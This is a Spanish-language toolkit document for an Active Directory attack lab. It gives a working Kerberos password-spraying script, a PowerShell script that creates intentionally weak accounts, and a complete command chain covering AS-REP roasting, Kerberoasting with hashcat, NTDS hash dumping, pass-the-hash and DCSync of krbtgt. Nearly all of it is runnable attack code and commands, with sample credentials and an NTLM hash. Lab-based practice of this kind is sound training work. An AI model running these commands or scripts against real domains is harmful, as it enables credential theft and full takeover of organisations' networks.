#  Scripts y Herramientas — AD Attack Lab

---

## SCRIPT 1 — password_spray.py

Script propio de Password Spraying via Kerberos usando Impacket.

```python
#!/usr/bin/env python3
"""Password Spraying tool para Active Directory via Kerberos"""
from impacket.krb5.kerberosv5 import getKerberosTGT
from impacket.krb5 import constants
from impacket.krb5.types import Principal
import argparse, sys

def spray(dc_ip, domain, users_file, password):
    with open(users_file) as f:
        users = [u.strip() for u in f.readlines()]
    valid = []
    for user in users:
        try:
            userName = Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
            tgt, _, _, _ = getKerberosTGT(userName, password, domain, dc_ip)
            print(f"[+] VALID: {user}:{password}")
            valid.append(user)
        except Exception as e:
            if 'KDC_ERR_PREAUTH_FAILED' in str(e): print(f"[-] {user}: invalid")
            elif 'KDC_ERR_CLIENT_REVOKED' in str(e): print(f"[!] {user}: LOCKED")
            else: print(f"[?] {user}: {str(e)}")
    return valid

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Password Spraying via Kerberos")
    parser.add_argument("-dc", "--dc-ip", required=True, help="IP del Domain Controller")
    parser.add_argument("-d", "--domain", required=True, help="Dominio (ej: lab.local)")
    parser.add_argument("-u", "--users", required=True, help="Fichero con lista de usuarios")
    parser.add_argument("-p", "--password", required=True, help="Contraseña a probar")
    args = parser.parse_args()

    found = spray(args.dc_ip, args.domain, args.users, args.password)
    print(f"\n[*] Usuarios válidos encontrados: {len(found)}")
    for u in found:
        print(f"    → {u}")
```

**Uso:**
```bash
python3 password_spray.py -dc 192.168.100.10 -d lab.local -u users.txt -p Password1
```

---

## SCRIPT 2 — setup_vulnerable_users.ps1

Script PowerShell para crear los usuarios vulnerables en el DC. Ejecutar en DC01 como Administrator.

```powershell
# setup_vulnerable_users.ps1
# Ejecutar en DC01 como Administrator
# SOLO para uso en laboratorio controlado

Import-Module ActiveDirectory

Write-Host "[*] Creando usuarios vulnerables para el lab..." -ForegroundColor Yellow

# Usuario con contraseña débil (Password Spraying)
New-ADUser -Name "john.doe" `
    -AccountPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force) `
    -Enabled $true `
    -Description "Target: Password Spraying"
Write-Host "[+] john.doe creado" -ForegroundColor Green

# Cuenta de servicio con SPN (Kerberoasting)
New-ADUser -Name "svc_sql" `
    -AccountPassword (ConvertTo-SecureString "Service2026!" -AsPlainText -Force) `
    -Enabled $true `
    -Description "Target: Kerberoasting"
Set-ADUser svc_sql -ServicePrincipalNames @{Add="MSSQLSvc/dc01.lab.local:1433"}
Write-Host "[+] svc_sql creado con SPN" -ForegroundColor Green

# Usuario sin pre-autenticacion Kerberos (AS-REP Roasting)
New-ADUser -Name "noauth.user" `
    -AccountPassword (ConvertTo-SecureString "Noauth123" -AsPlainText -Force) `
    -Enabled $true `
    -Description "Target: AS-REP Roasting"
Set-ADAccountControl noauth.user -DoesNotRequirePreAuth $true
Write-Host "[+] noauth.user creado sin pre-auth" -ForegroundColor Green

# Usuario administrador de backup
New-ADUser -Name "backup.admin" `
    -AccountPassword (ConvertTo-SecureString "Backup2026" -AsPlainText -Force) `
    -Enabled $true `
    -Description "Target: Privilege Escalation"
Write-Host "[+] backup.admin creado" -ForegroundColor Green

Write-Host "`n[*] Verificando usuarios creados:" -ForegroundColor Yellow
Get-ADUser -Filter * -Properties ServicePrincipalNames, DoesNotRequirePreAuth |
    Select-Object Name, Enabled, ServicePrincipalNames, DoesNotRequirePreAuth |
    Format-Table -AutoSize

Write-Host "`n[+] Setup completado." -ForegroundColor Green
```

**Uso:**
```powershell
# En DC01, PowerShell como Administrator
.\setup_vulnerable_users.ps1
```

---

## SCRIPT 3 — users.txt

Lista de usuarios del dominio para los ataques:

```
john.doe
svc_sql
noauth.user
backup.admin
administrator
```

**Crear en Kali:**
```bash
echo -e 'john.doe\nsvc_sql\nnoauth.user\nbackup.admin\nadministrator' > users.txt
```

---

## HERRAMIENTAS UTILIZADAS

### Impacket (v0.14.0.dev0)
Suite de herramientas Python para protocolos de red Windows.

| Herramienta | Uso en este lab |
|---|---|
| `impacket-GetNPUsers` | AS-REP Roasting — obtener hashes de usuarios sin pre-auth |
| `impacket-GetUserSPNs` | Kerberoasting — obtener hashes TGS de cuentas con SPN |
| `impacket-secretsdump` | Volcar hashes NTLM del SAM y NTDS.dit |
| `bloodhound-python` | Recolector de datos para BloodHound |

```bash
sudo pip3 install impacket --break-system-packages
```

---

### Hashcat (v7.1.2)
Cracker de hashes por GPU/CPU con soporte para múltiples modos.

| Modo | Hash type | Uso |
|---|---|---|
| `-m 18200` | Kerberos 5 AS-REP | Crackear hashes de AS-REP Roasting |
| `-m 13100` | Kerberos 5 TGS-REP | Crackear hashes de Kerberoasting |
| `-m 1000` | NTLM | Crackear hashes NTLM del secretsdump |

```bash
# AS-REP Roasting
hashcat -m 18200 hash_asrep.txt /usr/share/wordlists/rockyou.txt --force

# Kerberoasting
hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt --force
```

---

### Kerbrute (v1.0.3)
Herramienta Go para enumerar y bruteforcear usuarios de Kerberos.

```bash
# Instalación
wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64
chmod +x kerbrute_linux_amd64 && sudo mv kerbrute_linux_amd64 /usr/local/bin/kerbrute

# Password Spraying
kerbrute passwordspray --dc 192.168.100.10 --domain lab.local users.txt 'Password1'

# Enumeración de usuarios
kerbrute userenum --dc 192.168.100.10 --domain lab.local users.txt
```

---

### CrackMapExec
Framework para pentesting de redes Windows/AD.

```bash
# Pass-the-Hash contra SMB
crackmapexec smb 192.168.100.10 -u administrator -H 'HASH_NTLM'

# Verificar credenciales en toda la subred
crackmapexec smb 192.168.100.0/24 -u administrator -p PASSWORD

# Volcar hashes NTDS
crackmapexec smb 192.168.100.10 -u administrator -p PASSWORD --ntds
```

---

### BloodHound Community Edition
Plataforma de análisis de Active Directory para encontrar rutas de escalada de privilegios.

```bash
# Setup inicial
bloodhound-setup

# Iniciar
bloodhound

# Recolectar datos del dominio
bloodhound-python -u john.doe -p Password1 -d lab.local \
    -dc dc01.lab.local -ns 192.168.100.10 --zip -c All
```

Acceder en: `http://localhost:8080`

Queries útiles en BloodHound:
- `Find Shortest Paths to Domain Admins`
- `Find All Domain Admins`
- `Find Principals with DCSync Rights`
- `Shortest Paths to Unconstrained Delegation Systems`

---

## COMANDOS DE LA CADENA DE ATAQUE COMPLETA

```bash
# ─── RECONOCIMIENTO ────────────────────────────────────────────

# Crear lista de usuarios
echo -e 'john.doe\nsvc_sql\nnoauth.user\nbackup.admin\nadministrator' > users.txt

# ─── ATAQUE 1: Password Spraying ───────────────────────────────
kerbrute passwordspray --dc 192.168.100.10 --domain lab.local users.txt 'Password1'
# Alternativa con script propio:
python3 password_spray.py -dc 192.168.100.10 -d lab.local -u users.txt -p Password1

# ─── ATAQUE 2: AS-REP Roasting ─────────────────────────────────
impacket-GetNPUsers lab.local/ -dc-ip 192.168.100.10 -no-pass -usersfile users.txt
echo '$krb5asrep$23$noauth.user@LAB.LOCAL:HASH...' > hash_asrep.txt
hashcat -m 18200 hash_asrep.txt /usr/share/wordlists/rockyou.txt --force
# Resultado: noauth.user:Noauth123

# ─── ATAQUE 3: Kerberoasting ───────────────────────────────────
impacket-GetUserSPNs lab.local/john.doe:Password1 -dc-ip 192.168.100.10 \
    -request -outputfile tgs_hashes.txt
hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt --force
# Resultado: svc_sql:Service2026!

# ─── ATAQUE 4: SecretsDump ─────────────────────────────────────
impacket-secretsdump lab.local/administrator:abc123@192.168.100.10
# Obtiene todos los hashes NTLM del dominio

# ─── ATAQUE 5: Pass-the-Hash ───────────────────────────────────
crackmapexec smb 192.168.100.10 -u administrator -H '3ec585243c919f4217175e1918e07780'
# Resultado: Pwn3d!

# ─── ATAQUE 6: DCSync ──────────────────────────────────────────
impacket-secretsdump -just-dc-user krbtgt lab.local/administrator@192.168.100.10 \
    -hashes 'aad3b435b51404eeaad3b435b51404ee:3ec585243c919f4217175e1918e07780'
# Obtiene hash de krbtgt → Golden Ticket posible
```
